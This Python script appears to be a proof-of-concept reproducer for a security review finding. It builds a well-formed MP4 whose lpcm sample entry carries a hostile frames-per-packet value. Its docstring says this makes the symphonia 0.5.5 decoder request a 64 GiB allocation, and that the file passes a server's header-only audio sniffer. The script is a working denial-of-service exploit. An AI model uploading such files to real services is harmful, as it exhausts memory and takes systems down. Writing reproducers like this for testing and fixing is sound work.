#!/usr/bin/env python3
"""Write a small MP4 whose only track is an `lpcm` (version 2) sample entry
with a hostile `lpcm_frames_per_packet` (review finding R13-1).

    python3 make_mp4.py OUT.mp4 [--channels N] [--bits B] [--flags F] [--fpp N]

Defaults: 2 channels, 64-bit little-endian float (flags 1), frames per
packet 0xFFFFFFFF -> symphonia 0.5.5 asks for 2^32 x 2 x 8 B = 64 GiB when
the PCM decoder is made. The file is a well-formed ISO BMFF: ftyp, moov
(mvhd, trak/tkhd, mdia/mdhd/hdlr 'soun', minf/smhd/stbl with stsd, stts,
stsc, stsz, stco) and an mdat holding one packet of silence. It starts with
`....ftyp`, which is all the server's `media::audio` sniffer looks at.
"""
import argparse
import struct


def box(kind, *payload):
    body = b"".join(payload)
    return struct.pack(">I", 8 + len(body)) + kind + body


def full(kind, version, flags, *payload):
    return box(kind, struct.pack(">I", (version << 24) | flags), *payload)


def build(channels=2, bits=64, flags=1, fpp=0xFFFFFFFF, rate=48000.0, packets=1):
    frame_bytes = channels * bits // 8
    packet = b"\0" * frame_bytes  # one frame of silence
    ftyp = box(b"ftyp", b"M4A ", struct.pack(">I", 0), b"M4A isomqt  ")

    # Audio sample entry, version 2 (QuickTime sound description v2).
    entry = (
        b"\0" * 6 + struct.pack(">H", 1)          # reserved, data reference index
        + struct.pack(">H", 2) + b"\0" * 6        # version 2, revision, vendor
        + struct.pack(">HH", 3, 16)               # always 3, always 16
        + struct.pack(">hH", -2, 0)               # always -2, packet size 0
        + struct.pack(">I", 0x00010000)           # always 65536
        + struct.pack(">I", 72)                   # sizeOfStructOnly (ignored)
        + struct.pack(">d", rate)                 # sample rate
        + struct.pack(">I", channels)
        + struct.pack(">I", 0x7F000000)           # reserved, checked
        + struct.pack(">I", bits)                 # constBitsPerChannel
        + struct.pack(">I", flags)                # formatSpecificFlags
        + struct.pack(">I", frame_bytes)          # constBytesPerAudioPacket
        + struct.pack(">I", fpp)                  # constLPCMFramesPerAudioPacket
    )
    stsd = full(b"stsd", 0, 0, struct.pack(">I", 1), box(b"lpcm", entry))
    # `packets` packets, each the same bytes: one chunk per packet, every
    # chunk at the same offset.
    stts = full(b"stts", 0, 0, struct.pack(">III", 1, packets, 1))
    stsc = full(b"stsc", 0, 0, struct.pack(">IIII", 1, 1, 1, 1))
    stsz = full(b"stsz", 0, 0, struct.pack(">II", len(packet), packets))  # fixed size
    # stco offset is patched once the size of moov is known.

    def moov(chunk_offset):
        stco = full(b"stco", 0, 0, struct.pack(">I", packets), struct.pack(">I", chunk_offset) * packets)
        stbl = box(b"stbl", stsd, stts, stco, stsc, stsz)  # stco first: FFmpeg checks stsc against it
        smhd = full(b"smhd", 0, 0, struct.pack(">HH", 0, 0))
        minf = box(b"minf", smhd, stbl)
        mdhd = full(b"mdhd", 0, 0, struct.pack(">IIIIHH", 0, 0, int(rate), 1, 0x55C4, 0))
        hdlr = full(b"hdlr", 0, 0, struct.pack(">I", 0), b"soun", b"\0" * 12, b"sound\0")
        mdia = box(b"mdia", mdhd, hdlr, minf)
        tkhd = full(b"tkhd", 0, 7, struct.pack(">IIIII", 0, 0, 1, 0, 1), b"\0" * 8,
                    struct.pack(">hhHH", 0, 0, 0x0100, 0),
                    struct.pack(">9I", 0x10000, 0, 0, 0, 0x10000, 0, 0, 0, 0x40000000),
                    struct.pack(">II", 0, 0))
        trak = box(b"trak", tkhd, mdia)
        mvhd = full(b"mvhd", 0, 0, struct.pack(">IIII", 0, 0, int(rate), 1),
                    struct.pack(">IH", 0x10000, 0x0100), b"\0" * 10,
                    struct.pack(">9I", 0x10000, 0, 0, 0, 0x10000, 0, 0, 0, 0x40000000),
                    b"\0" * 24, struct.pack(">I", 2))
        return box(b"moov", mvhd, trak)

    head = len(ftyp) + len(moov(0)) + 8  # + mdat header
    return ftyp + moov(head) + box(b"mdat", packet)


if __name__ == "__main__":
    p = argparse.ArgumentParser()
    p.add_argument("out")
    p.add_argument("--channels", type=int, default=2)
    p.add_argument("--bits", type=int, default=64)
    p.add_argument("--flags", type=int, default=1, help="1 float, 2 big-endian, 4 signed")
    p.add_argument("--fpp", type=lambda s: int(s, 0), default=0xFFFFFFFF)
    p.add_argument("--packets", type=int, default=1, help="packets, all the same bytes")
    a = p.parse_args()
    data = build(a.channels, a.bits, a.flags, a.fpp, packets=a.packets)
    with open(a.out, "wb") as f:
        f.write(data)
    print(f"{a.out}: {len(data)} bytes")
